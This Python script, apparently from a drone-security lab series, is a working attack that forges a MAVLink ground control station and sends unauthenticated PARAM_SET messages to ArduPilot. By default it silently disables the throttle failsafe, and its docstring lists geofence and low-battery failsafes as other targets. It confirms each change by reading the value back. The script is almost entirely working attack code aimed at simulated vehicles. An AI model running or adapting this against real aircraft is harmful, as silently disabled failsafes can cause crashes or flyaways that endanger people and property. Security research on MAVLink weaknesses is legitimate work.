#!/usr/bin/env python3
"""Attack 5 - Parameter tampering (silently reconfigure the autopilot).

Threat: configuration integrity. Parameters (failsafes, geofence, limits, RTL
altitude...) are set over MAVLink with PARAM_SET, which is unauthenticated. The
attacker, posing as the GCS, reads a parameter, overwrites it, and reads it back
to confirm. No operator action is required and the change is persistent.

Default target: FS_THR_ENABLE -> 0. FS_THR_ENABLE is the radio/throttle
failsafe; the stock vehicle boots with it at 1 (enabled). Forcing it to 0
silently disables the failsafe that would otherwise RTL/LAND if the control
link drops - so a later link loss goes unhandled. Alternatives (via --param/--value):
  FENCE_ENABLE  0   disable the geofence (only visibly changes if the fence was
                    enabled; the stock lab vehicle boots with FENCE_ENABLE=0)
  BATT_LOW_VOLT 0   disable the low-battery failsafe
(Note: ArduCopter SITL answers a by-name PARAM_REQUEST_READ for some params but
not others mid-boot; FS_THR_ENABLE answers reliably. The write path is identical
for any param.)

Proof of effect: we capture the PARAM_VALUE before, send PARAM_SET, and capture
the PARAM_VALUE after - the autopilot echoes the new value, confirming the write.
The sniffer records the PARAM_SET and both PARAM_VALUE frames.

Run inside the attacker container (on linknet, can reach mcast:).
"""
import argparse
import sys
import time

from pymavlink import mavutil

M = mavutil.mavlink
VEHICLE = 1


def log(msg):
    print(f"[attack5 {time.strftime('%H:%M:%S')}] {msg}", flush=True)


class SpoofedGCS:
    def __init__(self, conn="mcast:", sysid=255, compid=190):
        self.m = mavutil.mavlink_connection(conn, source_system=sysid,
                                            source_component=compid,
                                            dialect="ardupilotmega")

    def heartbeat(self):
        self.m.mav.heartbeat_send(M.MAV_TYPE_GCS, M.MAV_AUTOPILOT_INVALID, 0, 0, 0)

    def read_param(self, name, timeout=10):
        """PARAM_REQUEST_READ by name; return the echoed value or None.

        The request is re-sent every second: a single request is easily lost
        while the autopilot is busy (e.g. arming), so we keep asking.
        """
        end = time.time() + timeout
        next_req = 0.0
        while time.time() < end:
            if time.time() >= next_req:
                self.m.mav.param_request_read_send(VEHICLE, 1, name.encode(), -1)
                self.heartbeat()
                next_req = time.time() + 1.0
            msg = self.m.recv_match(type="PARAM_VALUE", blocking=True, timeout=0.5)
            if msg and msg.param_id.strip("\x00") == name:
                return msg.param_value
        return None

    def set_param(self, name, value, timeout=10):
        """PARAM_SET, then wait for the vehicle's PARAM_VALUE echo (the write ack).

        Re-sent every second until the autopilot echoes the new value.
        """
        end = time.time() + timeout
        next_req = 0.0
        while time.time() < end:
            if time.time() >= next_req:
                self.m.mav.param_set_send(VEHICLE, 1, name.encode(), float(value),
                                          M.MAV_PARAM_TYPE_REAL32)
                self.heartbeat()
                next_req = time.time() + 1.0
            msg = self.m.recv_match(type="PARAM_VALUE", blocking=True, timeout=0.5)
            if msg and msg.param_id.strip("\x00") == name:
                return msg.param_value
        return None


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--conn", default="mcast:")
    ap.add_argument("--param", default="FS_THR_ENABLE", help="parameter to tamper with")
    ap.add_argument("--value", type=float, default=0.0, help="malicious value to write")
    a = ap.parse_args()

    g = SpoofedGCS(a.conn)
    g.heartbeat()
    log("joined the link as GCS sysid 255 / compid 190 (forged)")

    # Give the link a moment and make sure the vehicle is there.
    end = time.time() + 30
    while time.time() < end and not g.m.recv_match(type="HEARTBEAT", blocking=True, timeout=2):
        g.heartbeat()

    before = g.read_param(a.param)
    if before is None:
        sys.exit(f"could not read {a.param} - is SITL up and does the param exist?")
    log(f"BEFORE: {a.param} = {before}")

    log(f"INJECT: PARAM_SET {a.param} = {a.value} (as the GCS)")
    echoed = g.set_param(a.param, a.value)
    time.sleep(0.5)
    after = g.read_param(a.param)
    log(f"AFTER:  {a.param} = {after}  (write echo: {echoed})")

    changed = after is not None and abs(after - a.value) < 1e-6 and after != before
    log("RESULT: " + (f"SUCCESS - {a.param} silently changed {before} -> {after}"
                      if changed else "value not confirmed changed (check param name / SITL)"))
    sys.exit(0 if changed else 2)


if __name__ == "__main__":
    main()
